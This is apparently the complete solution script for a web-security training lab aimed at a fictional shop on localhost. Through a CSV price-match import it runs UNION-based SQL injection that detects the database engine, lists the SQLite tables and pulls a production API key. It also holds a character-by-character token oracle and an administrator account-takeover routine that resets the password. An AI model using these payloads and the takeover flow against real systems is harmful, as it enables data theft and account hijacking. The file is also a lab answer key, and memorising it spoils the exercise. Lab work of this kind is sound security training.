#!/usr/bin/env python3
"""REST-VH-03: Price-match import file. Complete solution script.

Reads the Helpdesk Sync production API key through the price-match import, which takes a CSV file. Each line's
SKU reaches the query; a quoted CSV field can hold the commas a UNION needs. The engine has to be recognised
first: it is SQLite, so the tables are listed in sqlite_master.

Usage: python3 solve.py --shop http://127.0.0.1:8380 --cookie '<nexamart_session of the launched tab>'

Standard library only, no internet needed; runs in under a minute.
"""
import argparse
import http.cookies
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LEARNER = ("casey.morgan", "NexaShop!24")
NEW_PASSWORD = "Takeover-Pass-2024!"
TOKEN_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"  # reset tokens: 20 lowercase letters and digits


class Failed(Exception):
    """A step did not answer as the vulnerable build does (for example on the patched build)."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Shop:
    """A small HTTP client for the shop: keeps its cookies and does not follow redirects."""

    def __init__(self, base: str, cookie: str):
        self.base = base.rstrip("/")
        self.cookies = {"nexamart_session": cookie}
        self.opener = urllib.request.build_opener(_NoRedirect)

    def request(self, method, path, body=None, headers=None):
        headers = dict(headers or {})
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if isinstance(body, str):
            body = body.encode("utf-8")
        req = urllib.request.Request(self.base + path, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                status, hdrs, data = r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            status, hdrs, data = e.code, e.headers, e.read()
        for raw in hdrs.get_all("Set-Cookie") or []:
            jar = http.cookies.SimpleCookie()
            jar.load(raw)
            self.cookies.update({name: morsel.value for name, morsel in jar.items()})
        return status, {k.lower(): v for k, v in hdrs.items()}, data.decode("utf-8", "replace")


def call(shop, method, path, key=None, body=None, headers=None):
    """One API request; JSON bodies are encoded here. Returns (status, headers, parsed JSON or None, text)."""
    headers = dict(headers or {})
    if key:
        headers["Authorization"] = f"Bearer {key}"
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body)
        headers.setdefault("Content-Type", "application/json")
    status, hdrs, text = shop.request(method, path, body, headers)
    try:
        data = json.loads(text)
    except ValueError:
        data = None
    return status, hdrs, data, text


def post_form(shop, path, fields, page=None):
    status, _, html = shop.request("GET", page or path)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not m:
        raise Failed(f"no form on {page or path} (HTTP {status})")
    body = urllib.parse.urlencode(dict(fields, csrf_token=m.group(1)))
    return shop.request("POST", path, body, {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(shop, username, password):
    status, headers, _ = post_form(shop, "/account/login", {"username": username, "password": password})
    if status != 302:
        raise Failed(f"could not sign in as {username}")
    return headers.get("location", "")


def api_key(shop):
    """The signed-in account's API key, from the account page."""
    _, _, html = shop.request("GET", "/account")
    m = re.search(r'value="(nxk_[0-9]+_[0-9a-f]{24})"', html)
    if not m:
        raise Failed("no API key on the account page")
    return m.group(1)


def bisect(oracle, alphabet=TOKEN_ALPHABET, length=20):
    """Read a secret one character at a time; oracle(position, code) answers: is that character's code > code?"""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 0, len(alphabet) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, ord(alphabet[mid])):
                lo = mid + 1
            else:
                hi = mid
        out += alphabet[lo]
        print(f"  {pos:2d}/{length} {out}", file=sys.stderr)
    return out


def take_over(shop, token):
    """Use the reset token, choose a new password and sign in as administrator."""
    page = f"/account/reset-password?token={token}"
    if 'name="confirm"' not in shop.request("GET", page)[2]:
        raise Failed(f"the reset page rejected the token {token!r}")
    status, _, _ = post_form(shop, "/account/reset-password",
                             {"token": token, "password": NEW_PASSWORD, "confirm": NEW_PASSWORD}, page=page)
    if status != 302:
        raise Failed("the new password was not accepted")
    if "/admin" not in sign_in(shop, "administrator", NEW_PASSWORD):
        raise Failed("signed in, but not to the back office")


def main(solve):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--shop", default="http://127.0.0.1:8380", help="the shop's URL (default: %(default)s)")
    parser.add_argument("--cookie", required=True, help="the nexamart_session cookie of the tab the lab opened")
    parser.add_argument("--collab", default="", help="your collaborator domain, from the lab page (out-of-band labs)")
    args = parser.parse_args()
    started = time.monotonic()
    try:
        result = solve(Shop(args.shop, args.cookie), args)
    except Failed as exc:
        sys.exit(f"Failed: {exc}")
    print(f"Done in {time.monotonic() - started:.0f} s: {result}")


IMPORT = "/api/v2/imports/price-match?dryRun=true"


def lookup(shop, key, sku):
    """One CSV line whose SKU field is quoted, so it may contain commas and quotes."""
    csv_text = "sku,competitor,price\r\n" + '"' + sku.replace('"', '""') + '",Acme,1.00\r\n'
    status, _, data, _ = call(shop, "POST", IMPORT, key, csv_text, {"Content-Type": "text/csv"})
    if status != 200:
        raise Failed(f"the import answered {status}")
    return data["lines"][0]


def solve(shop, args):
    sign_in(shop, *LEARNER)
    key = api_key(shop)
    print("AUD-10013:", lookup(shop, key, "AUD-10013").get("matches"), file=sys.stderr)
    print("a quote:", lookup(shop, key, "AUD-10013'"), file=sys.stderr)
    # 1. Which engine? Only one of the version functions answers.
    for probe in ("@@version", "version()", "sqlite_version()"):
        line = lookup(shop, key, f"x' UNION SELECT {probe},2,3--")
        if line.get("matches"):
            print(probe, "->", line["matches"][0]["sku"], file=sys.stderr)
            break
    else:
        raise Failed("no UNION result")
    # 2. SQLite lists its tables in sqlite_master.
    tables = {m["sku"] for m in lookup(shop, key, "x' UNION SELECT name,sql,type FROM sqlite_master--")["matches"]}
    if "kb_integrations" not in tables:
        raise Failed("kb_integrations not found")
    # 3. The SKU field is at most 64 characters.
    rows = lookup(shop, key, "x'UNION SELECT provider,api_key,1 FROM kb_integrations--")["matches"]
    found = [m["name"] for m in rows if str(m["name"]).startswith("hdsync_prod_")]
    if not found:
        raise Failed("no production key")
    return f"Helpdesk Sync production key {found[0]}"


if __name__ == "__main__":
    main(solve)
